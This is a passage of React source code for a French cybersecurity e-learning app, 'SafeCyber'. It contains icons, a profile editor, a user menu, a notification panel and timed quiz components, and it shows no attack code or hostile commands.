@keyframes slideDown { from { opacity: 0; transform: translateY(-8px); } to { opacity: 1; transform: translateY(0); } }
@keyframes timerW { 0%,100% { opacity: 1; } 50% { opacity: .45; } }
@keyframes shake { 0%,100% { transform: translateX(0); } 25% { transform: translateX(-3px); } 75% { transform: translateX(3px); } }
@keyframes pop { 0% { transform: scale(0); opacity: 0; } 60% { transform: scale(1.15); } 100% { transform: scale(1); opacity: 1; } }

.au { animation: fadeUp .35s cubic-bezier(.4,0,.2,1) both; }
.as { animation: scaleIn .3s cubic-bezier(.4,0,.2,1) both; }
.d1 { animation-delay: .04s; } .d2 { animation-delay: .08s; } .d3 { animation-delay: .12s; } .d4 { animation-delay: .16s; } .d5 { animation-delay: .2s; }
.timer-w { animation: timerW .7s ease-in-out infinite; }
.do-shake { animation: shake .4s ease; }

/* ── Level bar ── */
.level-bar { display: inline-flex; align-items: center; gap: 5px; padding: 3px 10px; border-radius: 99px; background: rgba(251,191,36,.08); border: 1px solid rgba(251,191,36,.2); font-size: 11px; font-weight: 600; color: #fbbf24; }

@media(max-width:900px) { .sidebar { display: none; } .page { padding: 18px; } }
`;

/* ══════════════════════════════════════════════════════════════════════════════
   ICONS
══════════════════════════════════════════════════════════════════════════════ */
const Ic = {
  shield:  (c="currentColor",s=16)=><svg width={s} height={s} viewBox="0 0 24 24" fill="none" stroke={c} strokeWidth="1.7" strokeLinecap="round" strokeLinejoin="round"><path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/></svg>,
  home:    (c="currentColor",s=15)=><svg width={s} height={s} viewBox="0 0 24 24" fill="none" stroke={c} strokeWidth="1.7" strokeLinecap="round" strokeLinejoin="round"><path d="M3 9l9-7 9 7v11a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2z"/><polyline points="9 22 9 12 15 12 15 22"/></svg>,
  book:    (c="currentColor",s=15)=><svg width={s} height={s} viewBox="0 0 24 24" fill="none" stroke={c} strokeWidth="1.7" strokeLinecap="round" strokeLinejoin="round"><path d="M4 19.5A2.5 2.5 0 0 1 6.5 17H20"/><path d="M6.5 2H20v20H6.5A2.5 2.5 0 0 1 4 19.5v-15A2.5 2.5 0 0 1 6.5 2z"/></svg>,
  bar:     (c="currentColor",s=15)=><svg width={s} height={s} viewBox="0 0 24 24" fill="none" stroke={c} strokeWidth="1.7" strokeLinecap="round" strokeLinejoin="round"><line x1="18" y1="20" x2="18" y2="10"/><line x1="12" y1="20" x2="12" y2="4"/><line x1="6" y1="20" x2="6" y2="14"/></svg>,
  layers:  (c="currentColor",s=15)=><svg width={s} height={s} viewBox="0 0 24 24" fill="none" stroke={c} strokeWidth="1.7" strokeLinecap="round" strokeLinejoin="round"><polygon points="12 2 2 7 12 12 22 7 12 2"/><polyline points="2 17 12 22 22 17"/><polyline points="2 12 12 17 22 12"/></svg>,
  trophy:  (c="currentColor",s=15)=><svg width={s} height={s} viewBox="0 0 24 24" fill="none" stroke={c} strokeWidth="1.7" strokeLinecap="round" strokeLinejoin="round"><polyline points="8 21 12 21 16 21"/><line x1="12" y1="17" x2="12" y2="21"/><path d="M7 4H17l-1 7a5 5 0 0 1-5 5 5 5 0 0 1-5-5L7 4z"/><path d="M5 9H3a2 2 0 0 1-2-2V5h4"/><path d="M19 9h2a2 2 0 0 0 2-2V5h-4"/></svg>,
  lock:    (c="currentColor",s=13)=><svg width={s} height={s} viewBox="0 0 24 24" fill="none" stroke={c} strokeWidth="1.7" strokeLinecap="round" strokeLinejoin="round"><rect x="3" y="11" width="18" height="11" rx="2"/><path d="M7 11V7a5 5 0 0 1 10 0v4"/></svg>,
  check:   (c="currentColor",s=13)=><svg width={s} height={s} viewBox="0 0 24 24" fill="none" stroke={c} strokeWidth="2.5" strokeLinecap="round" strokeLinejoin="round"><polyline points="20 6 9 17 4 12"/></svg>,
  arrow:   (c="currentColor",s=14)=><svg width={s} height={s} viewBox="0 0 24 24" fill="none" stroke={c} strokeWidth="1.8" strokeLinecap="round" strokeLinejoin="round"><line x1="5" y1="12" x2="19" y2="12"/><polyline points="12 5 19 12 12 19"/></svg>,
  back:    (c="currentColor",s=14)=><svg width={s} height={s} viewBox="0 0 24 24" fill="none" stroke={c} strokeWidth="1.8" strokeLinecap="round" strokeLinejoin="round"><line x1="19" y1="12" x2="5" y2="12"/><polyline points="12 19 5 12 12 5"/></svg>,
  clock:   (c="currentColor",s=12)=><svg width={s} height={s} viewBox="0 0 24 24" fill="none" stroke={c} strokeWidth="1.7" strokeLinecap="round" strokeLinejoin="round"><circle cx="12" cy="12" r="10"/><polyline points="12 6 12 12 16 14"/></svg>,
  star:    (c="currentColor",s=12)=><svg width={s} height={s} viewBox="0 0 24 24" fill={c} stroke={c} strokeWidth="1.5" strokeLinecap="round" strokeLinejoin="round"><polygon points="12 2 15.09 8.26 22 9.27 17 14.14 18.18 21.02 12 17.77 5.82 21.02 7 14.14 2 9.27 8.91 8.26 12 2"/></svg>,
  user:    (c="currentColor",s=15)=><svg width={s} height={s} viewBox="0 0 24 24" fill="none" stroke={c} strokeWidth="1.7" strokeLinecap="round" strokeLinejoin="round"><path d="M20 21v-2a4 4 0 0 0-4-4H8a4 4 0 0 0-4 4v2"/><circle cx="12" cy="7" r="4"/></svg>,
  bell:    (c="currentColor",s=16)=><svg width={s} height={s} viewBox="0 0 24 24" fill="none" stroke={c} strokeWidth="1.7" strokeLinecap="round" strokeLinejoin="round"><path d="M18 8A6 6 0 0 0 6 8c0 7-3 9-3 9h18s-3-2-3-9"/><path d="M13.73 21a2 2 0 0 1-3.46 0"/></svg>,
  edit:    (c="currentColor",s=13)=><svg width={s} height={s} viewBox="0 0 24 24" fill="none" stroke={c} strokeWidth="1.7" strokeLinecap="round" strokeLinejoin="round"><path d="M11 4H4a2 2 0 0 0-2 2v14a2 2 0 0 0 2 2h14a2 2 0 0 0 2-2v-7"/><path d="M18.5 2.5a2.121 2.121 0 0 1 3 3L12 15l-4 1 1-4 9.5-9.5z"/></svg>,
  zap:     (c="currentColor",s=12)=><svg width={s} height={s} viewBox="0 0 24 24" fill="none" stroke={c} strokeWidth="1.8" strokeLinecap="round" strokeLinejoin="round"><polygon points="13 2 3 14 12 14 11 22 21 10 12 10 13 2"/></svg>,
  logout:  (c="currentColor",s=13)=><svg width={s} height={s} viewBox="0 0 24 24" fill="none" stroke={c} strokeWidth="1.7" strokeLinecap="round" strokeLinejoin="round"><path d="M9 21H5a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h4"/><polyline points="16 17 21 12 16 7"/><line x1="21" y1="12" x2="9" y2="12"/></svg>,
  xmark:   (c="currentColor",s=14)=><svg width={s} height={s} viewBox="0 0 24 24" fill="none" stroke={c} strokeWidth="2.2" strokeLinecap="round" strokeLinejoin="round"><line x1="18" y1="6" x2="6" y2="18"/><line x1="6" y1="6" x2="18" y2="18"/></svg>,
  chevron: (d="down",c="currentColor",s=12)=><svg width={s} height={s} viewBox="0 0 24 24" fill="none" stroke={c} strokeWidth="2" strokeLinecap="round" strokeLinejoin="round"><polyline points={d==="down"?"6 9 12 15 18 9":"6 15 12 9 18 15"}/></svg>,
};

/* ══════════════════════════════════════════════════════════════════════════════
   PROFILE MODAL
══════════════════════════════════════════════════════════════════════════════ */
function ProfileModal({ user, onSave, onClose }) {
  const [form, setForm] = useState({ prenom: user.prenom||"", nom: user.nom||"", email: user.email||"", age: user.age||"", classe: user.classe||"" });
  const set = (k, v) => setForm(f => ({ ...f, [k]: v }));

  return (
    <div className="modal-bg" onClick={e => e.target === e.currentTarget && onClose()}>
      <div className="as" style={{ width: "100%", maxWidth: 460, margin: "0 16px", background: "var(--surface)", border: "1px solid var(--border2)", borderRadius: 16, padding: "28px 30px" }}>
        {/* Header */}
        <div style={{ display: "flex", alignItems: "center", justifyContent: "space-between", marginBottom: 24 }}>
          <div style={{ display: "flex", alignItems: "center", gap: 10 }}>
            <div style={{ width: 28, height: 28, borderRadius: 8, background: "rgba(34,211,238,0.12)", border: "1px solid rgba(34,211,238,0.2)", display: "flex", alignItems: "center", justifyContent: "center" }}>
              {Ic.user("var(--accent)", 14)}
            </div>
            <span style={{ fontSize: 15, fontWeight: 600, color: "var(--text)" }}>Mon Profil</span>
          </div>
          <button className="btn btn-subtle btn-xs" style={{ borderRadius: "50%", padding: "6px" }} onClick={onClose}>
            {Ic.xmark("var(--text2)")}
          </button>
        </div>

        {/* Avatar */}
        <div style={{ textAlign: "center", marginBottom: 24 }}>
          <div style={{ width: 76, height: 76, borderRadius: "50%", background: "linear-gradient(135deg,var(--accent),var(--accent2))", display: "flex", alignItems: "center", justifyContent: "center", margin: "0 auto 8px", boxShadow: "0 0 24px rgba(34,211,238,0.2)" }}>
            {Ic.user("var(--bg)", 32)}
          </div>
          <div style={{ fontSize: 11, color: "var(--text3)", fontWeight: 500 }}>Avatar auto-généré</div>
        </div>

        {/* Form */}
        <div style={{ display: "flex", flexDirection: "column", gap: 14 }}>
          <div><label className="inp-label">Prénom</label><input className="inp" placeholder="Votre prénom" value={form.prenom} onChange={e => set("prenom", e.target.value)} /></div>
          <div><label className="inp-label">Nom</label><input className="inp" placeholder="Votre nom" value={form.nom} onChange={e => set("nom", e.target.value)} /></div>
          <div><label className="inp-label">Email</label><input className="inp" type="email" placeholder="Votre email" value={form.email} onChange={e => set("email", e.target.value)} /></div>
          <div><label className="inp-label">Âge</label><input className="inp" placeholder="Votre âge" value={form.age} onChange={e => set("age", e.target.value)} /></div>
          <div><label className="inp-label">Profession / Classe</label><input className="inp" placeholder="Ex: Développeur, Analyste SOC..." value={form.classe} onChange={e => set("classe", e.target.value)} /></div>
        </div>

        <div style={{ display: "flex", gap: 10, marginTop: 22 }}>
          <button className="btn btn-primary btn-lg" style={{ flex: 1, justifyContent: "center" }} onClick={() => onSave(form)}>
            {Ic.shield("var(--bg)", 14)} Sauvegarder
          </button>
          <button className="btn btn-ghost btn-lg" onClick={onClose}>Annuler</button>
        </div>
      </div>
    </div>
  );
}

/* ══════════════════════════════════════════════════════════════════════════════
   USER DROPDOWN
══════════════════════════════════════════════════════════════════════════════ */
function UserDropdown({ user, onEditProfile, onLogout }) {
  const [open, setOpen] = useState(false);
  const ref = useRef();
  useEffect(() => {
    const fn = e => { if (ref.current && !ref.current.contains(e.target)) setOpen(false); };
    document.addEventListener("mousedown", fn);
    return () => document.removeEventListener("mousedown", fn);
  }, []);

  const displayName = user.prenom ? `${user.prenom} ${user.nom || ""}`.trim() : "Professionnel";

  return (
    <div style={{ position: "relative" }} ref={ref}>
      <button onClick={() => setOpen(o => !o)} style={{ display: "flex", alignItems: "center", gap: 8, padding: "5px 12px 5px 5px", borderRadius: 8, background: "var(--surface2)", border: "1px solid var(--border2)", cursor: "pointer", transition: "all .15s" }}
        onMouseEnter={e => e.currentTarget.style.background = "var(--surface3)"}
        onMouseLeave={e => e.currentTarget.style.background = "var(--surface2)"}>
        <div style={{ width: 28, height: 28, borderRadius: "50%", background: "linear-gradient(135deg,var(--accent),var(--accent2))", display: "flex", alignItems: "center", justifyContent: "center", flexShrink: 0, fontSize: 10, fontWeight: 700, color: "var(--bg)", letterSpacing: ".02em" }}>
          {user.prenom && user.nom ? `${user.prenom[0]}${user.nom[0]}`.toUpperCase() : user.prenom ? user.prenom.slice(0,2).toUpperCase() : user.email ? user.email.slice(0,2).toUpperCase() : "SC"}
        </div>
        <div style={{ textAlign: "left" }}>
          <div style={{ fontSize: 12.5, fontWeight: 600, color: "var(--text)", lineHeight: 1.1 }}>{displayName}</div>
          <div style={{ fontSize: 10, color: "var(--text3)", fontWeight: 500 }}>Niveau Intermédiaire</div>
        </div>
        {Ic.chevron("down", "var(--text3)", 11)}
      </button>

      {open && (
        <div className="drop-panel" style={{ right: 0, width: 210, padding: "6px 0" }}>
          <div style={{ padding: "12px 16px 10px", borderBottom: "1px solid var(--border)" }}>
            <div style={{ width: 44, height: 44, borderRadius: "50%", background: "linear-gradient(135deg,var(--accent),var(--accent2))", display: "flex", alignItems: "center", justifyContent: "center", margin: "0 auto 8px", fontSize: 15, fontWeight: 700, color: "var(--bg)", letterSpacing: ".02em" }}>
              {user.prenom && user.nom ? `${user.prenom[0]}${user.nom[0]}`.toUpperCase() : user.prenom ? user.prenom.slice(0,2).toUpperCase() : user.email ? user.email.slice(0,2).toUpperCase() : "SC"}
            </div>
            <div style={{ textAlign: "center", fontSize: 12.5, fontWeight: 600, color: "var(--text)", marginBottom: 2 }}>{user.prenom ? `${user.prenom} ${user.nom||""}`.trim() : "Professionnel"}</div>
            <div style={{ textAlign: "center", fontSize: 11, color: "var(--text3)", fontWeight: 500 }}>{user.email || ""}</div>
          </div>
          <div style={{ padding: "6px 4px" }}>
            {[
              { icon: Ic.edit, label: "Modifier profil", action: () => { onEditProfile(); setOpen(false); }, color: "var(--text2)" },
              { icon: Ic.logout, label: "Déconnecter", action: () => { onLogout(); setOpen(false); }, color: "#f87171" },
            ].map(({ icon, label, action, color }) => (
              <button key={label} onClick={action} style={{ width: "100%", display: "flex", alignItems: "center", gap: 10, padding: "9px 14px", borderRadius: 7, background: "transparent", color, fontSize: 13, fontWeight: 500, transition: "background .13s", textAlign: "left" }}
                onMouseEnter={e => e.currentTarget.style.background = "var(--surface2)"}
                onMouseLeave={e => e.currentTarget.style.background = "transparent"}>
                {icon(color, 13)} {label}
              </button>
            ))}
          </div>
        </div>
      )}
    </div>
  );
}

/* ══════════════════════════════════════════════════════════════════════════════
   NOTIFICATION BELL — glass morphism style
══════════════════════════════════════════════════════════════════════════════ */
function NotifBell({ notifications, readIds, onMarkRead, onMarkAllRead }) {
  const [open, setOpen] = useState(false);
  const ref = useRef();
  const unread = notifications.filter(n => !readIds.has(n.id)).length;
  useEffect(() => {
    const fn = e => { if (ref.current && !ref.current.contains(e.target)) setOpen(false); };
    document.addEventListener("mousedown", fn);
    return () => document.removeEventListener("mousedown", fn);
  }, []);

  const iconBg = {
    "🛡️": "rgba(34,211,238,0.15)", "⭐": "rgba(251,191,36,0.15)",
    "🏅": "rgba(167,139,250,0.15)", "🔓": "rgba(52,211,153,0.15)",
    "🏆": "rgba(249,115,22,0.15)",
  };

  return (
    <div style={{ position: "relative" }} ref={ref}>
      {/* Bell button */}
      <button onClick={() => setOpen(o => !o)} style={{
        width: 36, height: 36, borderRadius: 8, cursor: "pointer",
        background: unread ? "rgba(251,191,36,0.08)" : "rgba(255,255,255,0.04)",
        border: `1px solid ${unread ? "rgba(251,191,36,0.28)" : "rgba(255,255,255,0.10)"}`,
        backdropFilter: "blur(8px)",
        display: "flex", alignItems: "center", justifyContent: "center",
        position: "relative", transition: "all .15s",
      }}>
        {Ic.bell(unread ? "#fbbf24" : "var(--text2)")}
        {unread > 0 && (
          <span style={{
            position: "absolute", top: -5, right: -5,
            minWidth: 17, height: 17, borderRadius: 99,
            background: "linear-gradient(135deg,#ef4444,#f87171)",
            fontSize: 9, fontWeight: 700, color: "#fff",
            display: "flex", alignItems: "center", justifyContent: "center",
            border: "1.5px solid var(--bg)", padding: "0 3px",
            boxShadow: "0 2px 8px rgba(239,68,68,0.4)",
          }}>{unread}</span>
        )}
      </button>

      {/* Panel */}
      {open && (
        <div style={{
          position: "absolute", top: "calc(100% + 10px)", right: 0, width: 340,
          background: "rgba(12,15,26,0.95)", backdropFilter: "blur(20px)",
          border: "1px solid rgba(255,255,255,0.10)",
          borderRadius: 16, overflow: "hidden",
          boxShadow: "0 20px 60px rgba(0,0,0,0.6), 0 0 0 1px rgba(34,211,238,0.05)",
          animation: "slideDown .18s ease", zIndex: 9999,
        }}>
          {/* Header */}
          <div style={{
            padding: "14px 18px 12px",
            borderBottom: "1px solid rgba(255,255,255,0.07)",
            display: "flex", alignItems: "center", justifyContent: "space-between",
            background: "linear-gradient(135deg,rgba(34,211,238,0.04),transparent)",
          }}>
            <div style={{ display: "flex", alignItems: "center", gap: 8 }}>
              <div style={{ width: 26, height: 26, borderRadius: 7, background: "rgba(251,191,36,0.12)", border: "1px solid rgba(251,191,36,0.2)", display: "flex", alignItems: "center", justifyContent: "center" }}>
                {Ic.bell("#fbbf24", 13)}
              </div>
              <span style={{ fontSize: 13.5, fontWeight: 700, color: "var(--text)" }}>Notifications</span>
              {unread > 0 && (
                <span style={{ padding: "1px 7px", borderRadius: 99, background: "rgba(239,68,68,0.12)", border: "1px solid rgba(239,68,68,0.25)", fontSize: 10, fontWeight: 700, color: "#f87171" }}>
                  {unread} nouveau{unread > 1 ? "x" : ""}
                </span>
              )}
            </div>
            {unread > 0 && (
              <button onClick={onMarkAllRead} style={{
                background: "rgba(34,211,238,0.08)", border: "1px solid rgba(34,211,238,0.18)",
                borderRadius: 7, padding: "4px 10px", fontSize: 11, fontWeight: 600,
                color: "var(--accent)", cursor: "pointer", transition: "all .14s",
              }}
                onMouseEnter={e => e.currentTarget.style.background = "rgba(34,211,238,0.14)"}
                onMouseLeave={e => e.currentTarget.style.background = "rgba(34,211,238,0.08)"}
              >Tout lire</button>
            )}
          </div>

          {/* List */}
          <div style={{ maxHeight: 320, overflowY: "auto" }}>
            {notifications.length === 0 ? (
              <div style={{ padding: "32px 20px", textAlign: "center" }}>
                <div style={{ fontSize: 32, marginBottom: 10, opacity: .5 }}>🔔</div>
                <div style={{ fontSize: 13, color: "var(--text3)" }}>Aucune notification</div>
              </div>
            ) : notifications.map((n, idx) => {
              const isR = readIds.has(n.id);
              const bg = iconBg[n.icon] || "rgba(255,255,255,0.06)";
              return (
                <div key={n.id} onClick={() => onMarkRead(n.id)}
                  style={{
                    display: "flex", gap: 12, alignItems: "flex-start",
                    padding: "12px 18px",
                    borderBottom: idx < notifications.length - 1 ? "1px solid rgba(255,255,255,0.05)" : "none",
                    cursor: "pointer",
                    background: isR ? "transparent" : "rgba(34,211,238,0.025)",
                    transition: "background .14s",
                    position: "relative",
                  }}
                  onMouseEnter={e => e.currentTarget.style.background = "rgba(255,255,255,0.04)"}
                  onMouseLeave={e => e.currentTarget.style.background = isR ? "transparent" : "rgba(34,211,238,0.025)"}
                >
                  {/* Icon bubble */}
                  <div style={{
                    width: 36, height: 36, borderRadius: 10, flexShrink: 0,
                    background: bg, border: "1px solid rgba(255,255,255,0.08)",
                    display: "flex", alignItems: "center", justifyContent: "center",
                    fontSize: 16, backdropFilter: "blur(4px)",
                  }}>{n.icon}</div>

                  {/* Content */}
                  <div style={{ flex: 1, minWidth: 0 }}>
                    <div style={{ fontSize: 13, fontWeight: isR ? 400 : 600, color: isR ? "var(--text2)" : "var(--text)", marginBottom: 3, lineHeight: 1.35 }}>{n.title}</div>
                    <div style={{ display: "flex", alignItems: "center", gap: 6 }}>
                      <div style={{ width: 5, height: 5, borderRadius: "50%", background: "var(--text3)", opacity: .5 }} />
                      <span style={{ fontSize: 11, color: "var(--text3)" }}>{n.time}</span>
                    </div>
                  </div>

                  {/* Unread dot */}
                  {!isR && (
                    <div style={{
                      width: 8, height: 8, borderRadius: "50%", flexShrink: 0, marginTop: 5,
                      background: "var(--accent)", boxShadow: "0 0 6px rgba(34,211,238,0.5)",
                    }} />
                  )}
                </div>
              );
            })}
          </div>

          {/* Footer */}
          <div style={{
            padding: "10px 18px",
            borderTop: "1px solid rgba(255,255,255,0.07)",
            background: "rgba(255,255,255,0.015)",
            display: "flex", alignItems: "center", justifyContent: "center",
          }}>
            <span style={{ fontSize: 11, color: "var(--text3)", fontWeight: 500 }}>
              {notifications.length} notification{notifications.length > 1 ? "s" : ""} · Sécurité SafeCyber
            </span>
          </div>
        </div>
      )}
    </div>
  );
}

/* ══════════════════════════════════════════════════════════════════════════════
   MINI QUIZ (par cours)
══════════════════════════════════════════════════════════════════════════════ */
function MiniQuiz({ quiz, accent, onComplete }) {
  const [qi, setQi] = useState(0);
  const [sel, setSel] = useState(null);
  const [answers, setAnswers] = useState({});
  const [phase, setPhase] = useState("quiz");
  const total = quiz.length;
  const score = quiz.reduce((a, q, i) => a + (answers[i] === q.a ? 1 : 0), 0);
  const pct = Math.round(score / total * 100);
  const passed = pct >= 50;

  const next = () => { if (qi < total - 1) { setQi(q => q + 1); setSel(null); } else setPhase("result"); };
  const pick = i => { if (sel !== null) return; setSel(i); setAnswers(p => ({ ...p, [qi]: i })); setTimeout(next, 900); };
  const q = quiz[qi];

  if (phase === "result") return (
    <div style={{ padding: "16px", background: passed ? "rgba(52,211,153,.05)" : "rgba(248,113,113,.05)", border: `1px solid ${passed ? "rgba(52,211,153,.2)" : "rgba(248,113,113,.18)"}`, borderRadius: 10, textAlign: "center" }}>
      <div style={{ fontSize: 24, marginBottom: 6 }}>{passed ? "✅" : "📘"}</div>
      <div style={{ fontSize: 13, fontWeight: 600, color: passed ? "#34d399" : "#f87171", marginBottom: 4 }}>{passed ? "Quiz validé" : "Score insuffisant"}</div>
      <div style={{ fontSize: 12, color: "var(--text3)", marginBottom: 12 }}>{score}/{total} ({pct}%)</div>
      {passed
        ? <button className="btn btn-xs" style={{ background: "rgba(52,211,153,.1)", color: "#34d399", border: "1px solid rgba(52,211,153,.2)" }} onClick={() => onComplete({ quiz, answers })}>Continuer {Ic.arrow("#34d399")}</button>
        : <button className="btn btn-xs btn-subtle" onClick={() => { setQi(0); setSel(null); setAnswers({}); setPhase("quiz"); }}>Réessayer</button>
      }
    </div>
  );

  return (
    <div style={{ padding: "16px", background: "rgba(255,255,255,.02)", border: "1px solid var(--border)", borderRadius: 10 }}>
      <div style={{ fontSize: 10, fontWeight: 600, color: "var(--text3)", textTransform: "uppercase", letterSpacing: ".07em", marginBottom: 10 }}>Mini Quiz — Q{qi + 1}/{total}</div>
      <div style={{ display: "flex", gap: 4, marginBottom: 12 }}>
        {quiz.map((_, i) => <div key={i} style={{ height: 2, flex: 1, borderRadius: 99, background: i < qi ? accent : i === qi ? "rgba(255,255,255,.4)" : "rgba(255,255,255,.06)", transition: "all .3s" }} />)}
      </div>
      <div style={{ fontSize: 13.5, fontWeight: 500, color: "var(--text)", marginBottom: 12, lineHeight: 1.55 }}>{q.q}</div>
      <div style={{ display: "flex", flexDirection: "column", gap: 7 }}>
        {q.opts.map((opt, i) => {
          let cls = "qopt";
          if (sel !== null) { if (i === q.a) cls += " q-correct"; else if (i === sel) cls += " q-wrong"; }
          return (
            <button key={i} className={cls} onClick={() => pick(i)} disabled={sel !== null} style={{ borderRadius: 8, fontSize: 13 }}>
              <span className="mono" style={{ width: 22, height: 22, borderRadius: 5, flexShrink: 0, display: "flex", alignItems: "center", justifyContent: "center", fontSize: 10, fontWeight: 500, background: "rgba(255,255,255,.06)", border: "1px solid var(--border2)", color: "var(--text3)" }}>
                {["A","B","C","D"][i]}
              </span>
              {opt}
            </button>
          );
        })}
      </div>
    </div>
  );
}

/* ══════════════════════════════════════════════════════════════════════════════
   SESSION QUIZ (évaluation finale)
══════════════════════════════════════════════════════════════════════════════ */
function SessionQuizView({ session, parcours, onComplete, onBack }) {
  const allQ = session.cours.flatMap(c => c.quiz);
  const QT = 90;
  const [qi, setQi] = useState(0);
  const [sel, setSel] = useState(null);
  const [answers, setAnswers] = useState({});
  const [phase, setPhase] = useState("quiz");
  const [t, setT] = useState(QT);
  const ref = useRef();
  const total = allQ.length;
  const score = allQ.reduce((a, q, i) => a + (answers[i] === q.a ? 1 : 0), 0);
  const pct = Math.round(score / total * 100);
  const passed = pct >= 60;

  const end = useCallback(() => { clearInterval(ref.current); setPhase("result"); }, []);
  const next = useCallback(() => { if (qi < total - 1) { setQi(q => q + 1); setSel(null); setT(QT); } else end(); }, [qi, total, end]);

  useEffect(() => {
    if (phase !== "quiz") return;
    ref.current = setInterval(() => setT(v => { if (v <= 1) { clearInterval(ref.current); next(); return QT; } return v - 1; }), 1000);
    return () => clearInterval(ref.current);
  }, [phase, next, qi]);

  const pick = i => { if (sel !== null) return; setSel(i); setAnswers(p => ({ ...p, [qi]: i })); setTimeout(next, 900); };
  const q = allQ[qi];
  const danger = t <= 15, warn = t <= 30 && !danger;
  const R = 20, C = 2 * Math.PI * R;

  if (phase === "result") return (
    <div className="as" style={{ maxWidth: 540, margin: "0 auto" }}>
      <div className="card" style={{ padding: "32px 28px" }}>
        <div style={{ textAlign: "center", paddingBottom: 24, borderBottom: "1px solid var(--border)", marginBottom: 24 }}>
          <div style={{ fontSize: 44, marginBottom: 12 }}>{passed ? "🏆" : "📘"}</div>
          <div className="serif" style={{ fontSize: 24, color: "var(--text)", marginBottom: 5, fontStyle: passed ? "italic" : "normal" }}>{passed ? "Session validée" : "Continuez vos efforts"}</div>
          <div style={{ fontSize: 12, color: "var(--text3)" }}>{passed ? "Vous pouvez accéder à la session suivante" : "Seuil requis : 60% minimum"}</div>
        </div>
        <div style={{ display: "grid", gridTemplateColumns: "repeat(3,1fr)", gap: 10, marginBottom: 20 }}>
          {[{ l: "Score", v: `${score}/${total}`, c: parcours.accent },
            { l: "Réussite", v: `${pct}%`, c: passed ? "#34d399" : "#fbbf24" },
            { l: "Seuil", v: "60%", c: "var(--text3)" }].map(({ l, v, c }) => (
            <div key={l} style={{ padding: "14px 10px", borderRadius: 8, background: "rgba(255,255,255,.025)", border: "1px solid var(--border)", textAlign: "center" }}>
              <div className="mono" style={{ fontSize: 20, color: c, marginBottom: 5, fontWeight: 500 }}>{v}</div>
              <div style={{ fontSize: 10, color: "var(--text3)", fontWeight: 600, textTransform: "uppercase", letterSpacing: ".06em" }}>{l}</div>
            </div>
          ))}
        </div>
        <div style={{ display: "flex", flexDirection: "column", gap: 5, marginBottom: 20 }}>
          {allQ.map((qq, i) => { const ok = answers[i] === qq.a; return (
            <div key={i} style={{ display: "flex", alignItems: "center", gap: 10, padding: "9px 12px", borderRadius: 8, background: "rgba(255,255,255,.02)", border: `1px solid ${ok ? "rgba(52,211,153,.15)" : "rgba(248,113,113,.12)"}` }}>
              <div style={{ width: 18, height: 18, borderRadius: "50%", background: ok ? "rgba(52,211,153,.12)" : "rgba(248,113,113,.1)", display: "flex", alignItems: "center", justifyContent: "center", flexShrink: 0 }}>
                {ok ? Ic.check("#34d399", 9) : <span style={{ color: "#f87171", fontSize: 9, fontWeight: 700 }}>✕</span>}
              </div>
              <div style={{ flex: 1, minWidth: 0 }}>
                <div style={{ fontSize: 11.5, color: "var(--text2)", overflow: "hidden", textOverflow: "ellipsis", whiteSpace: "nowrap" }}>{qq.q}</div>
                {!ok && <div style={{ fontSize: 11, color: parcours.accent, marginTop: 2 }}>{qq.opts[qq.a]}</div>}
              </div>
            </div>
          ); })}
        </div>
        <div style={{ display: "flex", gap: 10 }}>
          {passed
            ? <button className="btn btn-primary btn-lg" style={{ flex: 1 }} onClick={() => onComplete({ score, total, allQ, answers, passed, sessionTitle: session.title, moduleTitle: parcours.title })}>{Ic.arrow()} Continuer</button>
            : <button className="btn btn-primary btn-lg" style={{ flex: 1 }} onClick={() => { setQi(0); setSel(null); setAnswers({}); setT(QT); setPhase("quiz"); }}>Réessayer</button>
          }
          <button className="btn btn-ghost btn-lg" onClick={onBack}>Retour</button>
        </div>
      </div>
    </div>
  );

  return (
    <div className="au" style={{ maxWidth: 540, margin: "0 auto" }}>
      <div className="card" style={{ padding: "24px" }}>
        <div style={{ display: "flex", alignItems: "center", justifyContent: "space-between", marginBottom: 18 }}>
          <div style={{ flex: 1 }}>
            <div style={{ fontSize: 10, fontWeight: 600, color: "var(--text3)", letterSpacing: ".07em", textTransform: "uppercase", marginBottom: 9 }}>Évaluation finale — Q{qi + 1}/{total}</div>
            <div style={{ display: "flex", gap: 4 }}>
              {allQ.map((_, i) => <div key={i} style={{ height: 3, width: i === qi ? 24 : 14, borderRadius: 99, background: i < qi ? parcours.accent : i === qi ? "rgba(255,255,255,.4)" : "rgba(255,255,255,.06)", transition: "all .3s" }} />)}
            </div>
          </div>
          <div className={danger ? "do-shake" : ""} style={{ position: "relative", width: 50, height: 50, marginLeft: 16 }}>
            <svg width="50" height="50" style={{ transform: "rotate(-90deg)" }}>
              <circle cx="25" cy="25" r={R} fill="none" stroke="rgba(255,255,255,.06)" strokeWidth="3" />
              <circle cx="25" cy="25" r={R} fill="none" stroke={danger ? "#f87171" : warn ? "#fbbf24" : parcours.accent} strokeWidth="3" strokeDasharray={C} strokeDashoffset={C * (1 - t / QT)} strokeLinecap="round" style={{ transition: "stroke-dashoffset 1s linear,stroke .3s" }} />
            </svg>
            <div className={`mono ${danger ? "timer-w" : ""}`} style={{ position: "absolute", inset: 0, display: "flex", alignItems: "center", justifyContent: "center", fontSize: 11, fontWeight: 500, color: danger ? "#f87171" : warn ? "#fbbf24" : parcours.accent }}>{t}</div>
          </div>
        </div>
        <div className="sep" style={{ marginBottom: 18 }} />
        <h3 style={{ fontSize: 15, fontWeight: 500, color: "var(--text)", lineHeight: 1.6, marginBottom: 18 }}>{q.q}</h3>
        <div style={{ display: "flex", flexDirection: "column", gap: 8 }}>
          {q.opts.map((opt, i) => {
            let cls = "qopt";
            if (sel !== null) { if (i === q.a) cls += " q-correct"; else if (i === sel) cls += " q-wrong"; }
            return (
              <button key={i} className={cls} onClick={() => pick(i)} disabled={sel !== null}>
                <span className="mono" style={{ width: 24, height: 24, borderRadius: 5, flexShrink: 0, display: "flex", alignItems: "center", justifyContent: "center", fontSize: 10, fontWeight: 500, background: "rgba(255,255,255,.06)", border: "1px solid var(--border2)", color: "var(--text3)" }}>
                  {["A","B","C","D"][i]}
                </span>
                {opt}
              </button>
            );
          })}
        </div>
        {danger && <div className="au" style={{ marginTop: 12, padding: "9px 12px", borderRadius: 7, background: "rgba(248,113,113,.06)", border: "1px solid rgba(248,113,113,.18)", color: "#f87171", fontSize: 12, textAlign: "center" }}>Passage automatique dans {t}s</div>}
      </div>
    </div>
  );
}

/* ══════════════════════════════════════════════════════════════════════════════
   SESSION VIEW
══════════════════════════════════════════════════════════════════════════════ */
